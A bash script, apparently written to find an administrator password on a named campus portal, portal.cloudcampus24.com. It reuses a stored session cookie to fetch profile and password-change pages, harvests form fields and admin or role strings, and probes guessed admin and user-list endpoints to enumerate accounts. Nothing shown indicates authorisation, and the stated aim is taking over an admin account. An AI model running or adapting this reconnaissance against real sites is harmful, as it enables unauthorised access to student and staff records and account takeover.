#!/bin/bash
# Explore authenticated areas for admin password discovery

BASE_URL="https://portal.cloudcampus24.com"
COOKIE_FILE="/tmp/cloudcampus_auth_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Exploring Admin Access Points${NC}\n"
echo "================================================================================"
echo ""

# Check the interesting endpoints we found
interesting_urls=(
    "/UserProfile/ChangePassword"
    "/UserProfile/ProfileFull"
    "/Student/StudentProfile"
    "/Student/StudentProfile/GetStudent"
)

for url in "${interesting_urls[@]}"; do
    printf "${YELLOW}[*] Accessing: ${url}${NC}\n"
    content=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${url}")
    
    filename="/tmp/$(echo $url | tr '/' '_').html"
    echo "$content" > "$filename"
    
    # Check if page loaded successfully
    if echo "$content" | grep -qi "profile\|password\|user\|student" | grep -qvi "login"; then
        printf "${GREEN}[+] Page accessible${NC}\n"
        
        # Look for forms
        forms=$(echo "$content" | grep -Eo 'action="[^"]+"' | cut -d'"' -f2)
        if [ -n "$forms" ]; then
            printf "${CYAN}    Form actions found:${NC}\n"
            echo "$forms" | sed 's/^/        /'
        fi
        
        # Look for input fields
        inputs=$(echo "$content" | grep -Eo 'name="[^"]+"' | cut -d'"' -f2 | sort -u)
        if [ -n "$inputs" ]; then
            printf "${CYAN}    Input fields:${NC}\n"
            echo "$inputs" | sed 's/^/        /'
        fi
        
        # Look for user information
        if echo "$content" | grep -Eqi "admin|role|privilege"; then
            printf "${GREEN}[!] Contains admin/role information${NC}\n"
            echo "$content" | grep -Ei "admin|role|privilege" | head -5 | sed 's/^/        /'
        fi
        
        echo ""
    else
        printf "${YELLOW}    Page may require different access${NC}\n\n"
    fi
done

# Try to enumerate users via different methods
echo "================================================================================"
printf "${YELLOW}[*] Attempting User Enumeration${NC}\n"
echo "================================================================================"
echo ""

# Check if there's a user search or list functionality
search_endpoints=(
    "/api/users"
    "/api/user/search"
    "/User/Search"
    "/User/List"
    "/Admin/Users"
    "/Administration/Users"
    "/UserProfile/List"
    "/Student/List"
    "/Staff/List"
)

for endpoint in "${search_endpoints[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" "${BASE_URL}${endpoint}")
    status=$(echo "$response" | tail -1)
    content=$(echo "$response" | head -n -1)
    
    if [ "$status" = "200" ]; then
        printf "${GREEN}[+] Accessible: ${endpoint}${NC}\n"
        
        # Check if it contains user list
        if echo "$content" | grep -Eqi "admin|username|email|user.*list"; then
            printf "${CYAN}[!] Contains user information!${NC}\n"
            echo "$content" > "/tmp/$(echo $endpoint | tr '/' '_').html"
            
            # Try to extract admin username
            admin_refs=$(echo "$content" | grep -Eio "admin@[a-z0-9]+|admin.*@.*dcc")
            if [ -n "$admin_refs" ]; then
                printf "${GREEN}[!!!] Found admin references:${NC}\n"
                echo "$admin_refs" | sed 's/^/        /'
            fi
        fi
        echo ""
    fi
done

# Try to check current user's role and permissions
echo "================================================================================"
printf "${YELLOW}[*] Checking Current User Role and Permissions${NC}\n"
echo "================================================================================"
echo ""

# Get the dashboard again and analyze it more carefully
dashboard=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/")
echo "$dashboard" > /tmp/dashboard_detailed.html

# Look for role information
printf "${YELLOW}[*] Searching for role/permission information...${NC}\n"
role_info=$(echo "$dashboard" | grep -Eio "role.*['\"]student['\"]|role.*['\"]admin['\"]|role.*['\"]teacher['\"]" | head -5)
if [ -n "$role_info" ]; then
    printf "${GREEN}[+] Role information found:${NC}\n"
    echo "$role_info" | sed 's/^/    /'
fi

# Look for navigation menu to see what features are available
printf "\n${YELLOW}[*] Analyzing navigation menu...${NC}\n"
menu_items=$(echo "$dashboard" | grep -Eo '<a[^>]*href="[^"]+">.*</a>' | grep -v "javascript:" | head -20)
if [ -n "$menu_items" ]; then
    printf "${GREEN}[+] Available menu items:${NC}\n"
    echo "$menu_items" | grep -Eo 'href="[^"]+"' | cut -d'"' -f2 | sort -u | sed 's/^/    /'
fi

echo ""
echo "================================================================================"
printf "${CYAN}Analysis Complete${NC}\n"
echo "================================================================================"
